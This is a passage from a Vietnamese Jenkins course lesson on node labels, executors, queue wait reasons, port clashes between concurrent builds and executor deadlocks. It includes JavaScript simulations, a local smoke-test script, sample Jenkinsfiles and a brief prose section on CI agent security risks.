<div class="kv"><span class="k">Nhãn bạn gắn</span><span class="v"><code>linux</code>, <code>docker</code></span></div>
<div class="kv"><span class="k">Nhãn tự có</span><span class="v"><code>agent2</code> (chính là tên node)</span></div>
<div class="kv"><span class="k">Biểu thức khớp được</span><span class="v"><code>linux</code>, <code>agent2</code>, <code>linux &amp;&amp; !agent1</code></span></div>
</div>
<p>Vì tên cũng là nhãn, lý do chờ có thể nhắc tới <code>‘agent2’</code>. Nhưng đừng ghim tên máy trong Jenkinsfile: máy đó hỏng hay bị thay bằng node tên khác là build chờ mãi.</p>
<table>
<thead><tr><th>Biểu thức</th><th>Nghĩa</th></tr></thead>
<tbody>
<tr><td><code>a &amp;&amp; b</code></td><td>Node có cả hai nhãn</td></tr>
<tr><td><code>a || b</code></td><td>Có một trong hai là được</td></tr>
<tr><td><code>!a</code></td><td>Node không có nhãn a</td></tr>
<tr><td><code>(a || b) &amp;&amp; c</code></td><td>Ngoặc để nhóm. Thứ tự ưu tiên: <code>!</code>, rồi <code>&amp;&amp;</code>, rồi <code>||</code></td></tr>
<tr><td>để trống</td><td>Khớp mọi node</td></tr>
</tbody>
</table>
<p>Tài liệu còn có <code>-&gt;</code> (kéo theo) và <code>&lt;-&gt;</code> (khi và chỉ khi), ít gặp. Không dùng được ký tự đại diện (<code>node*</code>) hay biểu thức chính quy. <code>agent any</code> nghĩa là "máy nào cũng được".</p>
<p>Mỗi node còn có ô <strong>Usage</strong> (cách dùng): "Use this node as much as possible" (nhận việc càng nhiều càng tốt) hoặc "Only build jobs with label expressions matching this node" (chỉ nhận việc có biểu thức label khớp nó). Lựa chọn sau dành cho máy đắt hoặc nhạy cảm, để <code>agent any</code> của người khác không chiếm mất.</p>

<h3>Chạy thử từng bước 2: đoán xem build rơi vào đâu</h3>
<p>Tạo <code>jgc-lab/b12</code>. Tệp <code>nodes.yaml</code> dưới đây là định dạng riêng của mô phỏng, không phải cấu hình Jenkins.</p>
<pre><code class="language-yaml"># Danh sách node tự đặt cho mô phỏng (KHÔNG phải định dạng cấu hình của Jenkins)
nodes:
  - ten: built-in
    executors: 0
    labels: []
  - ten: agent1
    executors: 1
    labels: [linux]
  - ten: agent2
    executors: 2
    labels: [linux, docker]
  - ten: may-win
    executors: 1
    labels: [windows]
    chiNhanDungNhan: true
  - ten: may-gpu
    executors: 1
    labels: [gpu]
    offline: true</code></pre>
<p><code>01-label.mjs</code> (cần <code>js-yaml@4</code> đã cài trong <code>jgc-lab</code>):</p>
<pre><code class="language-javascript">// Biểu thức label chọn node nào, và nếu chưa chạy được thì vì sao?
import fs from 'node:fs';
import yaml from 'js-yaml';

console.log('MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo jenkins.io/doc/pipeline/steps/workflow-durable-task-step (label)');
const { nodes } = yaml.load(fs.readFileSync(new URL('./nodes.yaml', import.meta.url), 'utf8'));

// Đọc biểu thức: !  rồi  &amp;&amp;  rồi  ||  (ưu tiên giảm dần), có ngoặc. Bỏ qua -&gt; và &lt;-&gt;.
function khop(bieuThuc, labels) {
  const tu = bieuThuc.match(/&amp;&amp;|&#92;|&#92;||!|&#92;(|&#92;)|[&#92;w.-]+/g) ?? [];
  if (tu.length === 0) return true; // biểu thức rỗng khớp mọi node
  let i = 0;
  const don = () =&gt; {
    const t = tu[i++];
    if (t === '!') return !don();
    if (t === '(') { const v = hoac(); i++; return v; }
    return labels.includes(t);
  };
  const va = () =&gt; { let v = don(); while (tu[i] === '&amp;&amp;') { i++; v = don() &amp;&amp; v; } return v; };
  const hoac = () =&gt; { let v = va(); while (tu[i] === '||') { i++; v = va() || v; } return v; };
  return hoac();
}

const ban = new Map(); // node -&gt; số executor đang bận
function xin(bt) {
  // node "chỉ nhận đúng nhãn" không nhận việc không ghi label
  // tên node cũng là một nhãn: [...n.labels, n.ten]
  const ung = nodes.filter((n) =&gt; khop(bt, [...n.labels, n.ten]) &amp;&amp; !(bt === '' &amp;&amp; n.chiNhanDungNhan));
  const song = ung.filter((n) =&gt; !n.offline &amp;&amp; n.executors &gt; 0);
  const trong = song.find((n) =&gt; (ban.get(n.ten) ?? 0) &lt; n.executors);
  const ten = bt === '' ? '(agent any)' : bt;
  let kq;
  if (trong) {
    const so = ban.get(trong.ten) ?? 0;
    ban.set(trong.ten, so + 1);
    kq = &#96;CHẠY trên &#36;{trong.ten}, executor số &#36;{so}&#96;;
  } else if (ung.length === 0) kq = &#96;CHỜ: There are no nodes with the label ‘&#36;{bt}’&#96;;
  else if (ung.every((n) =&gt; n.offline)) kq = &#96;CHỜ: All nodes of label ‘&#36;{bt}’ are offline&#96;;
  else kq = bt === '' ? 'CHỜ: Waiting for next available executor' : &#96;CHỜ: Waiting for next available executor on ‘&#36;{bt}’&#96;;
  console.log(&#96;&#36;{ten.padEnd(20)} khớp [&#36;{ung.map((n) =&gt; n.ten).join(', ')}]&#96;.padEnd(52) + &#96; -&gt; &#36;{kq}&#96;);
}

console.log('Các build tới lần lượt, chưa build nào xong:');
['linux', 'linux &amp;&amp; docker', 'linux &amp;&amp; !docker', 'windows || linux', 'linux', 'gpu', 'node22', ''].forEach(xin);</code></pre>
<p>Chạy <code>node 01-label.mjs</code>:</p>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo jenkins.io/doc/pipeline/steps/workflow-durable-task-step (label)
Các build tới lần lượt, chưa build nào xong:
linux                khớp [agent1, agent2]           -&gt; CHẠY trên agent1, executor số 0
linux &amp;&amp; docker      khớp [agent2]                   -&gt; CHẠY trên agent2, executor số 0
linux &amp;&amp; !docker     khớp [agent1]                   -&gt; CHỜ: Waiting for next available executor on ‘linux &amp;&amp; !docker’
windows || linux     khớp [agent1, agent2, may-win]  -&gt; CHẠY trên agent2, executor số 1
linux                khớp [agent1, agent2]           -&gt; CHỜ: Waiting for next available executor on ‘linux’
gpu                  khớp [may-gpu]                  -&gt; CHỜ: All nodes of label ‘gpu’ are offline
node22               khớp []                         -&gt; CHỜ: There are no nodes with the label ‘node22’
(agent any)          khớp [built-in, agent1, agent2, may-gpu] -&gt; CHỜ: Waiting for next available executor</div>
<p>Trong mã, <code>[...n.labels, n.ten]</code> là "các nhãn được gắn, cộng thêm tên node" (<code>ten</code> = tên), đúng luật nhãn tự có ở mục Label.</p>
<p>Hãy đoán trước rồi đối chiếu. Dòng ba chờ dù <code>agent2</code> còn ghế, vì <code>agent2</code> có nhãn <code>docker</code> nên bị <code>!docker</code> loại. Hai dòng <code>gpu</code> và <code>node22</code> trông giống nhau trên giao diện (đều "chờ") nhưng cách sửa khác hẳn: một bên bật máy lên, một bên sửa nhãn.</p>
<p>Mô phỏng giữ đúng luật khớp nhãn và ô Usage. Nó đơn giản hoá hai điều: luôn chọn node đầu tiên còn trống (Jenkins thật chọn theo cách của nó, đừng trông vào thứ tự), và chỉ dùng ba câu lý do. Nguyên văn các câu đó lấy từ mã nguồn lõi Jenkins (nhánh master); bản bạn dùng có thể hiển thị khác chút.</p>

<h3>Executor và hàng đợi: đọc lý do chờ</h3>
<p>Một node có thể có 0 hoặc nhiều executor, bằng số việc nó chạy được cùng lúc. Việc nhiều hơn suất thì nằm hàng đợi. Rê chuột hoặc bấm vào mục đang chờ, Jenkins cho biết lý do:</p>
<table>
<thead><tr><th>Lý do hiện ra</th><th>Nghĩa</th><th>Việc làm</th></tr></thead>
<tbody>
<tr><td>Waiting for next available executor (on …)</td><td>Có máy khớp, đang bận hết</td><td>Xem build nào đang giữ suất, giữ bao lâu</td></tr>
<tr><td>There are no nodes with the label ‘…’</td><td>Không node nào mang nhãn đó</td><td>So chính tả nhãn trong Jenkinsfile với node</td></tr>
<tr><td>All nodes of label ‘…’ are offline / ‘…’ is offline</td><td>Có máy khớp nhưng mất kết nối</td><td>Mở log của node</td></tr>
<tr><td>‘…’ doesn’t have label ‘…’</td><td>Node được nhắc tới không đủ nhãn</td><td>Đọc cùng các dòng lý do khác</td></tr>
<tr><td>In the quiet period. Expires in …</td><td>Jenkins cố ý đợi một chút trước khi chạy</td><td>Chờ hết hạn</td></tr>
</tbody>
</table>

<h3>Chạy thử từng bước 3: thêm executor thì bớt chờ bao nhiêu</h3>
<p>Sáu build tới cách nhau một phút, mỗi build sáu phút. Các con số là <em>giả định</em> để tính, không phải số đo.</p>
<pre><code class="language-javascript">// Cùng một loạt build, đổi số executor: ai chờ bao lâu?
console.log('MÔ PHỎNG (không phải Jenkins thật) — quy tắc: mỗi executor chạy một việc, việc thừa nằm hàng đợi (jenkins.io/doc/book/glossary)');
console.log('GIẢ ĐỊNH: 6 build tới ở phút 0,1,2,3,4,5; mỗi build 6 phút; máy đủ khoẻ, không build nào làm chậm build nào');

const builds = [0, 1, 2, 3, 4, 5].map((toi, i) =&gt; ({ ten: &#96;#&#36;{i + 1}&#96;, toi, phut: 6 }));
for (const executors of [1, 2, 3, 6]) {
  const ranhLuc = Array(executors).fill(0);
  const cho = [];
  let cuoi = 0;
  for (const b of builds) {
    const e = ranhLuc.indexOf(Math.min(...ranhLuc));
    const batDau = Math.max(b.toi, ranhLuc[e]);
    ranhLuc[e] = batDau + b.phut;
    cho.push(batDau - b.toi);
    cuoi = Math.max(cuoi, ranhLuc[e]);
  }
  console.log(&#96;&#36;{executors} executor: phút chờ từng build = &#36;{cho.map((c) =&gt; String(c).padStart(2)).join(' ')} | build cuối xong ở phút &#36;{cuoi}&#96;);
}
// Ước lượng nhanh: số executor bận trung bình = tốc độ build tới x thời gian mỗi build
const moiGio = 20, phutMoiBuild = 6;
console.log(&#96;ước lượng: &#36;{moiGio} build/giờ x &#36;{phutMoiBuild} phút = &#36;{(moiGio / 60) * phutMoiBuild} executor bận trung bình (chưa tính giờ cao điểm)&#96;);</code></pre>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — quy tắc: mỗi executor chạy một việc, việc thừa nằm hàng đợi (jenkins.io/doc/book/glossary)
GIẢ ĐỊNH: 6 build tới ở phút 0,1,2,3,4,5; mỗi build 6 phút; máy đủ khoẻ, không build nào làm chậm build nào
1 executor: phút chờ từng build =  0  5 10 15 20 25 | build cuối xong ở phút 36
2 executor: phút chờ từng build =  0  0  4  4  8  8 | build cuối xong ở phút 19
3 executor: phút chờ từng build =  0  0  0  3  3  3 | build cuối xong ở phút 14
6 executor: phút chờ từng build =  0  0  0  0  0  0 | build cuối xong ở phút 11
ước lượng: 20 build/giờ x 6 phút = 2 executor bận trung bình (chưa tính giờ cao điểm)</div>
<p>Đi từ 1 lên 2 executor, build cuối xong ở phút 19 thay vì 36. Đi từ 3 lên 6, chỉ bớt từ 14 xuống 11. Thêm suất giúp nhiều lúc đang thiếu, rồi giúp ít dần.</p>
<p>Dòng cuối là phép ước lượng nhanh: <em>số suất bận trung bình = số build tới mỗi giờ × số giờ mỗi build</em>. Với 20 build/giờ, mỗi build 6 phút (0,1 giờ), được 2. Đó là mức <em>trung bình</em>: giờ cao điểm trước hạn nộp sẽ cao hơn, nên cấp đúng 2 suất thì vẫn xếp hàng. Hãy thay bằng số của dự án bạn.</p>

<h3>Bao nhiêu executor là quá nhiều</h3>
<p>Mô phỏng trên giả định các build không làm chậm nhau. Trên máy thật, executor <em>không tạo thêm CPU</em>. Tài liệu Managing Nodes nói: một executor mỗi node là cấu hình an toàn nhất; một executor mỗi lõi CPU có thể ổn nếu các việc đều nhỏ; và phải theo dõi CPU, RAM, I/O (đọc ghi đĩa, mạng) cẩn thận.</p>
<p>Đo thử: cho nhiều "build giả" chỉ ăn CPU chạy cùng lúc.</p>
<pre><code class="language-javascript">// Nhiều việc nặng CPU chạy cùng lúc trên một máy: mỗi việc chậm đi bao nhiêu?
import { spawn } from 'node:child_process';
import os from 'node:os';

// Một "build giả": băm dữ liệu một số vòng cố định (chỉ ăn CPU, 1 luồng)
const viec = "const c=require('node:crypto');let b=Buffer.alloc(1&lt;&lt;20,1);for(let i=0;i&lt;600;i++)b[0]=c.createHash('sha256').update(b).digest()[0]";

const mot = () =&gt; new Promise((xong, hong) =&gt; {
  const t0 = performance.now();
  spawn(process.execPath, ['-e', viec], { stdio: 'ignore' })
    .on('exit', (ma) =&gt; (ma === 0 ? xong((performance.now() - t0) / 1000) : hong(new Error('mã ' + ma))));
});

console.log(&#96;máy này: &#36;{os.availableParallelism()} lõi CPU | một lần chạy, máy khác sẽ ra số khác&#96;);
console.log('chạy cùng lúc | tổng (giây) | mỗi việc trung bình (giây) | việc/giây');
for (const n of [1, 2, 5, 10, 20, 40]) {
  const t0 = performance.now();
  const ds = await Promise.all(Array.from({ length: n }, mot));
  const tong = (performance.now() - t0) / 1000;
  const tb = ds.reduce((a, b) =&gt; a + b, 0) / n;
  console.log(&#96;&#36;{String(n).padStart(13)} | &#36;{tong.toFixed(2).padStart(11)} | &#36;{tb.toFixed(2).padStart(26)} | &#36;{(n / tong).toFixed(1).padStart(9)}&#96;);
}</code></pre>
<div class="out">máy này: 10 lõi CPU | một lần chạy, máy khác sẽ ra số khác
chạy cùng lúc | tổng (giây) | mỗi việc trung bình (giây) | việc/giây
            1 |        0.31 |                       0.31 |       3.3
            2 |        0.31 |                       0.31 |       6.4
            5 |        0.33 |                       0.33 |      14.9
           10 |        0.52 |                       0.44 |      19.2
           20 |        1.18 |                       1.14 |      16.9
           40 |        2.75 |                       2.61 |      14.6</div>
<p>Đo trên máy soạn (macOS arm64, Node 26.8.1, 10 lõi) — máy bạn sẽ khác. Trong lần chạy này, tới 10 việc cùng lúc thì số việc xong mỗi giây còn tăng. Vượt số lõi, mỗi việc chậm hẳn đi <em>và</em> tổng năng suất giảm. Build thật còn tranh RAM và đĩa, thứ mà đoạn đo này không chạm tới.</p>
<p>Đọc <a href="/courses/operating-systems-for-developers">Operating Systems for Developers</a> nếu muốn hiểu hệ điều hành chia CPU thế nào. Chuyện tự thêm bớt agent theo hàng đợi sẽ học ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-10-2-co-gian">bài 10.2</a>.</p>

<h3>Hai executor trên một máy: dùng chung nhiều hơn bạn tưởng</h3>
<p>Hai build trên cùng agent có workspace riêng (cùng một job chạy chồng thì Jenkins cấp thư mục thứ hai, thường thấy hậu tố <code>@2</code>). Nhưng chúng chung <strong>cổng mạng</strong>, thư mục <code>/tmp</code>, cache của công cụ và Docker daemon (tiến trình nền của Docker). Cổng là ví dụ đau nhất.</p>
<p>Script <code>ci/smoke.sh</code> của LabFlow bật app ở một cổng rồi gọi thử các route. Script dưới chạy <em>đúng script đó</em> trên hai bản sao: <code>ban-tot</code> và <code>ban-hong</code> (đã đổi tên route <code>/api/phong</code>). Cổng 20400 thay cho 3000. Đây là tiến trình thật, không phải Jenkins; hai build được dựng bằng tay.</p>
<pre><code class="language-bash"><span class="tok-comment"># đứng trong jgc-lab/b12; "labflow" là repo của bạn từ lab 0.1</span>
cp -R ../labflow ban-tot
cp -R ../labflow ban-hong
<span class="tok-comment"># sửa ban-hong/src/server.mjs: đổi '/api/phong' thành '/api/phong-moi'</span></code></pre>
<pre><code class="language-bash">#!/usr/bin/env bash
# Hai executor trên CÙNG một máy: hai build smoke test cùng một cổng thì sao?
set -euo pipefail
cd "$(dirname "$0")"

tom() { grep -E '^([0-9]{3} |SMOKE)' | sed 's/^/    /'; }

echo "1) Bản HỎNG (mất route /api/phong), chạy một mình:"
PORT=20400 ban-hong/ci/smoke.sh 2&gt;/dev/null | tom || true

# Build A (bản tốt) đang chạy trên executor 0 và đang giữ cổng 20400
PORT=20400 node ban-tot/src/server.mjs &amp;
pidA=$!
trap 'kill "$pidA" 2&gt;/dev/null || true' EXIT
curl -fs --retry 20 --retry-delay 1 --retry-connrefused -o /dev/null http://127.0.0.1:20400/health

echo "2) Vẫn bản HỎNG đó, nhưng build A đang giữ cổng 20400:"
PORT=20400 ban-hong/ci/smoke.sh 2&gt;/dev/null | tom || true

echo "3) Mỗi executor một cổng: PORT = 20400 + EXECUTOR_NUMBER (ở đây giả đặt = 1):"
EXECUTOR_NUMBER=1
PORT=$((20400 + EXECUTOR_NUMBER)) ban-hong/ci/smoke.sh 2&gt;/dev/null | tom || true</code></pre>
<div class="out">1) Bản HỎNG (mất route /api/phong), chạy một mình:
    200 /health
    404 /api/phong
    200 /api/trung?phong=A1&amp;tu=8&amp;den=10
    SMOKE HONG
2) Vẫn bản HỎNG đó, nhưng build A đang giữ cổng 20400:
    200 /health
    200 /api/phong
    200 /api/trung?phong=A1&amp;tu=8&amp;den=10
    SMOKE OK
3) Mỗi executor một cổng: PORT = 20400 + EXECUTOR_NUMBER (ở đây giả đặt = 1):
    200 /health
    404 /api/phong
    200 /api/trung?phong=A1&amp;tu=8&amp;den=10
    SMOKE HONG</div>
<p>Lần 2 là điều nguy hiểm nhất một pipeline có thể làm: <strong>báo xanh cho bản hỏng</strong>. App của build B không mở được cổng và chết, nhưng <code>curl</code> vẫn được trả lời, bởi app của build A. Không dòng nào đỏ.</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">A</span><div class="lz-nbody"><div class="lz-ntitle">Executor 0: build A bật app bản tốt</div><div class="lz-nsub">Chiếm cổng 20400.</div></div></div>
<div class="lz-node"><span class="lz-badge">B</span><div class="lz-nbody"><div class="lz-ntitle">Executor 1: build B bật app bản hỏng</div><div class="lz-nsub">Không chiếm được cổng, chạy nền nên script không dừng.</div></div></div>
<div class="lz-node"><span class="lz-badge">!</span><div class="lz-nbody"><div class="lz-ntitle">B gọi 127.0.0.1:20400</div><div class="lz-nsub">Người trả lời là A. B ghi SMOKE OK.</div></div></div>
</div>
<p>Cách sửa trong Jenkins: biến <code>EXECUTOR_NUMBER</code> là số của executor đang chạy build, đếm từ 0, khác nhau giữa các executor trên cùng một máy.</p>
<pre><code class="language-text">sh 'PORT=$((3000 + EXECUTOR_NUMBER)) ./ci/smoke.sh'</code></pre>
<p>(Dòng này không chạy trong bài — cần Jenkins; phép cộng cổng tương đương đã chạy ở lần 3 phía trên.) Nó không cứu được khi hai node khác nhau thật ra nằm trên cùng một máy. Cách chắc hơn là mỗi build một container có mạng riêng (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-1-docker-agent">bài 3.1</a>), và để smoke test kiểm rằng tiến trình nó vừa bật còn sống.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "đã bật disableConcurrentBuilds() rồi, không đụng nhau đâu".</strong> Tuỳ chọn đó chỉ cấm chạy chồng trong <em>một job</em>. Job LabFlow và job của đội khác vẫn cùng ngồi trên hai executor của một agent. Cách tránh: coi cổng, tên container, tệp trong <code>/tmp</code> là tài nguyên chung và đặt tên theo build.</p></div>

<h3>Executor bị giữ trong lúc không làm gì</h3>
<p>Khai <code>agent</code> ở đầu pipeline nghĩa là chiếm một suất từ đầu tới cuối. <code>agent none</code> ở đầu rồi khai agent cho từng stage thì suất chỉ bị giữ khi stage đó chạy. Mô phỏng ba cách viết trên một agent chỉ có một suất:</p>
<pre><code class="language-javascript">// Pipeline nào giữ executor trong lúc không làm gì? Khi nào tự khoá chết?
console.log('MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo jenkins.io/doc/book/pipeline/syntax (agent, input, options)');

// 'xin' = vào một khối agent (chiếm 1 executor), 'tra' = ra khỏi khối đó
function chay(ten, executors, kichBan) {
  console.log(&#96;&#92;n== &#36;{ten} (&#36;{executors} executor nhãn linux)&#96;);
  let trong = executors;
  for (const [viec, moTa] of kichBan) {
    if (viec === 'xin') {
      if (trong === 0) {
        console.log(&#96;  &#36;{moTa}: xin executor, còn 0 -&gt; chờ&#96;);
        console.log('  KẸT: executor đang bị chính build này giữ, nó chỉ trả khi stage trên chạy xong');
        return;
      }
      trong--;
      console.log(&#96;  &#36;{moTa}: lấy 1 executor (còn trống &#36;{trong})&#96;);
    } else if (viec === 'tra') {
      trong++;
      console.log(&#96;  &#36;{moTa}: trả executor (còn trống &#36;{trong})&#96;);
    } else console.log(&#96;  &#36;{moTa} | build khác dùng được &#36;{trong} executor&#96;);
  }
  console.log('  XONG');
}

chay('A: agent ở đầu pipeline, stage con lại xin agent', 1, [
  ['xin', 'agent đầu pipeline'],
  ['xin', "stage('Test') agent riêng"],
]);
chay('B: duyệt tay bên trong steps', 1, [
  ['xin', 'agent đầu pipeline'],
  ['lam', 'test'],
  ['lam', 'input chờ người duyệt'],
  ['lam', 'deploy'],
  ['tra', 'hết pipeline'],
]);
chay('C: agent none, input đặt ở mức stage', 1, [
  ['xin', "stage('Test')"],
  ['lam', 'test'],
  ['tra', "stage('Test') xong"],
  ['lam', 'input chờ người duyệt'],
  ['xin', "stage('Deploy')"],
  ['lam', 'deploy'],
  ['tra', "stage('Deploy') xong"],
]);</code></pre>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo jenkins.io/doc/book/pipeline/syntax (agent, input, options)

== A: agent ở đầu pipeline, stage con lại xin agent (1 executor nhãn linux)
  agent đầu pipeline: lấy 1 executor (còn trống 0)
  stage('Test') agent riêng: xin executor, còn 0 -&gt; chờ
  KẸT: executor đang bị chính build này giữ, nó chỉ trả khi stage trên chạy xong

== B: duyệt tay bên trong steps (1 executor nhãn linux)
  agent đầu pipeline: lấy 1 executor (còn trống 0)
  test | build khác dùng được 0 executor
  input chờ người duyệt | build khác dùng được 0 executor
  deploy | build khác dùng được 0 executor
  hết pipeline: trả executor (còn trống 1)
  XONG

== C: agent none, input đặt ở mức stage (1 executor nhãn linux)
  stage('Test'): lấy 1 executor (còn trống 0)
  test | build khác dùng được 0 executor
  stage('Test') xong: trả executor (còn trống 1)
  input chờ người duyệt | build khác dùng được 1 executor
  stage('Deploy'): lấy 1 executor (còn trống 0)
  deploy | build khác dùng được 0 executor
  stage('Deploy') xong: trả executor (còn trống 1)
  XONG</div>
<p><strong>A là khoá chết</strong> (deadlock): build giữ suất duy nhất và chờ chính suất đó. Máy có 2 suất vẫn kẹt được nếu hai build như vậy cùng chạy. <strong>B</strong> không kẹt nhưng bắt cả đội chờ một người bấm nút. <strong>C</strong> trả suất trong lúc chờ duyệt, vì theo tài liệu, <code>input</code> đặt ở <em>mức stage</em> dừng lại trước khi vào <code>agent</code> của stage đó. Lúc ấy pipeline chờ trên controller bằng flyweight executor (xem "Vì sao không build trên controller").</p>
<p>Cách C viết thành <code>Jenkinsfile</code>:</p>
<pre><code class="language-text">pipeline {
  agent none
  stages {
    stage('Test') {
      agent { label 'linux' }
      steps {
        sh './ci/test.sh'
      }
    }
    stage('Deploy thu') {
      input {
        message 'Deploy?'
      }
      agent { label 'linux' }
      steps {
        sh 'echo deploy-gia'
      }
    }
  }
}</code></pre>
<p>Đổi lại: hai stage có thể rơi vào hai máy, nên tệp không tự đi theo (nhớ <code>stash</code> ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-1-neu-da-hoc-gha">bài 1.1</a>).</p>
<p>Một chi tiết về <code>timeout</code> (giới hạn thời gian): thời gian chờ máy có được tính hay không còn tuỳ <code>agent</code> khai ở đâu.</p>
<table>
<thead><tr><th>Cách viết</th><th>Thời gian chờ cấp agent</th></tr></thead>
<tbody>
<tr><td><code>timeout</code> đầu pipeline, <code>agent</code> cũng ở đầu pipeline</td><td>Lần chờ cấp agent đó <strong>không</strong> tính</td></tr>
<tr><td><code>timeout</code> đầu pipeline, <code>agent none</code> + agent theo stage</td><td>Thời gian các stage chờ máy <strong>vẫn nằm trong</strong> timeout của pipeline</td></tr>
<tr><td><code>timeout</code> trong <code>options</code> của một <code>stage</code></td><td><strong>Có</strong> tính</td></tr>
</tbody>
</table>
<p>Muốn một stage không chờ máy vô hạn, đặt timeout ở stage. Dùng <code>agent none</code> mà đặt timeout toàn pipeline thì nhớ cộng cả thời gian xếp hàng và chờ duyệt vào con số.</p>

<h3>Chạy thử từng bước 4: nhìn label, hàng đợi và khoá chết trên Jenkins của bạn</h3>
<p>Cần <code>agent1</code> (nhãn <code>linux</code>) và <code>agent2</code> (nhãn <code>linux ws</code>) cùng online. Tạo job Pipeline tên <code>jgc-label</code>, dán "Pipeline script":</p>
<pre><code class="language-text">pipeline {
  agent none
  stages {
    stage('Test') {
      agent { label 'linux &amp;&amp; !ws' }
      steps {
        sh 'echo "node=$NODE_NAME executor=$EXECUTOR_NUMBER"'
      }
    }
    stage('Smoke') {
      agent { label 'ws' }
      steps {
        sh 'echo "node=$NODE_NAME executor=$EXECUTOR_NUMBER"'
      }
    }
  }
}</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có Jenkins) — trên máy bạn, cần thấy:</strong> stage Test in <code>node=agent1</code>, stage Smoke in <code>node=agent2</code>, mỗi dòng kèm số executor. Sau đó tắt agent2 (Ctrl+C) rồi Build Now: Test vẫn chạy, Smoke nằm chờ và hàng đợi nêu lý do liên quan tới việc agent2 offline (có thể gọi thẳng tên <code>‘agent2’</code>, dù Jenkinsfile xin nhãn <code>ws</code>). <strong>Đạt khi:</strong> bật lại agent2 thì build đang chờ tự chạy tiếp, không phải bấm lại.</p></div>
<p>Bây giờ cố tình tạo khoá chết, có sẵn đường thoát:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux &amp;&amp; !ws' }
  stages {
    stage('Test') {
      options { timeout(time: 2, unit: 'MINUTES') }
      agent { label 'linux &amp;&amp; !ws' }
      steps {
        sh 'echo khong-bao-gio-toi-day'
      }
    }
  }
}</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài — trên máy bạn, cần thấy:</strong> build bắt đầu, stage Test không chạy được lệnh nào vì suất duy nhất của <code>agent1</code> đang do chính build này giữ; sau khoảng hai phút, timeout của stage dừng build. <strong>Đạt khi:</strong> dòng <code>khong-bao-gio-toi-day</code> không xuất hiện trong log. Đừng thử trên Jenkins dùng chung.</p></div>

<h3>Nếu… thì sao</h3>
<ul>
<li><strong>Nếu agent tự dưng offline dù mạng bình thường?</strong> Jenkins theo dõi mỗi node: dung lượng đĩa, chỗ trống thư mục tạm, swap (vùng đĩa dùng đỡ RAM), lệch đồng hồ, thời gian phản hồi. Vượt ngưỡng cấu hình thì node bị đưa offline. Đọc lý do trên trang node trước khi bấm nối lại.</li>
<li><strong>Nếu agent chết giữa lúc build?</strong> Đừng cho là build đã làm xong hay chưa làm gì. Với bước deploy, kiểm trạng thái thật của môi trường trước khi chạy lại.</li>
<li><strong>Nếu controller khởi động lại?</strong> Cả đội mất giao diện và hàng đợi tạm dừng. Controller là một điểm hỏng chung, nên nâng cấp nó phải có lịch (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-10-1-sao-luu-nang-cap">bài 10.1</a>).</li>
</ul>

<h3>Góc kẻ xấu</h3>
<p>Quy tắc để nhớ: <strong>build thấy được mọi thứ mà máy chạy nó cho thấy</strong>. Ai sửa được Jenkinsfile hay một script được gọi, kể cả một gói npm có script cài đặt, là chạy được lệnh trên agent.</p>
<ul>
<li>Trên built-in node, "mọi thứ" là cả controller.</li>
<li>Trên agent cố định dùng chung, build sau gặp lại tệp, cache và tiến trình do build trước để lại.</li>
<li>Secret inbound bị lộ thì người khác có thể nối vào giả làm node đó và nhận build gửi cho nó. Đừng dán secret vào chat hay ticket; lộ thì xoá node đó và tạo node mới với <strong>tên khác</strong> (giữ nguyên label nên Jenkinsfile không phải sửa). Tạo lại cùng tên không đổi secret: Jenkins tính nó (bằng HMAC, một kiểu băm có khoá) từ <em>tên node</em> và khoá của controller, nên kẻ đã lấy được vẫn nối vào được.</li>
<li>SSH chọn "Non verifying Verification Strategy" (không kiểm host key) thì controller không còn biết mình đang nói chuyện với đúng máy.</li>
</ul>
<p>Sự cố thật cho thấy vì sao máy chạy CI là mục tiêu: theo thông báo chính thức của <strong>Codecov năm 2021</strong>, script Bash Uploader mà nhiều pipeline tải về chạy đã bị sửa để gửi biến môi trường của CI, trong đó có bí mật, ra ngoài. Khách hàng phải đổi toàn bộ bí mật CI. Bài học: tách agent theo mức tin cậy, chỉ đưa bí mật vào đúng stage cần, và đừng chạy script tải từ mạng mà không kiểm. Cô lập build không tin cậy sẽ học ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-3-bao-mat-agent">bài 3.3</a>.</p>

<h3>cuongthai.com: một VPS thì có cần controller và agent không</h3>
<p>cuongthai.com đã làm tay đúng một ý của bài này. Build ảnh ngay trên VPS đang phục vụ web từng bị hệ điều hành giết vì hết RAM (exit 137) khi build song song, và cache build từng phình trên chính đĩa chứa PostgreSQL. Nay ảnh được build ở máy nhà, VPS chỉ kéo về và tráo. Nói bằng chữ của Jenkins: máy giữ thứ quan trọng không nhận việc build, và "số suất" của máy build phải hợp với RAM nó có.</p>
<p>Chưa đáng dựng Jenkins cho việc đó: một người, một máy build, một script chạy tay. Controller và agent đáng giá khi nhiều đội, nhiều loại máy (Linux, Windows, máy trong mạng khách) cùng cần xếp hàng có trật tự và phân quyền.</p>

<h3>Ở công ty làm thế nào</h3>
<ul>
<li>Built-in node để 0 executor. Mọi build chạy trên agent.</li>
<li>Nhãn là một danh sách được thống nhất và ghi lại, theo khả năng của máy.</li>
<li>Agent cho deploy production tách riêng, dùng nhãn riêng và bật "chỉ nhận job khớp nhãn".</li>
<li>Pipeline có bước chờ người duyệt thì không giữ suất trong lúc chờ.</li>
<li>Agent dùng một lần (container, pod) ngày càng được ưa hơn máy cố định (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-2-k8s-agent">bài 3.2</a>).</li>
<li>Intern hay gặp ticket "build kẹt hàng đợi". Trình tự: đọc lý do chờ, mở trang node, so nhãn, xem ai đang giữ executor, rồi mới báo người quản Jenkins kèm bằng chứng. Đừng tự tăng số executor hay bật lại built-in node.</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
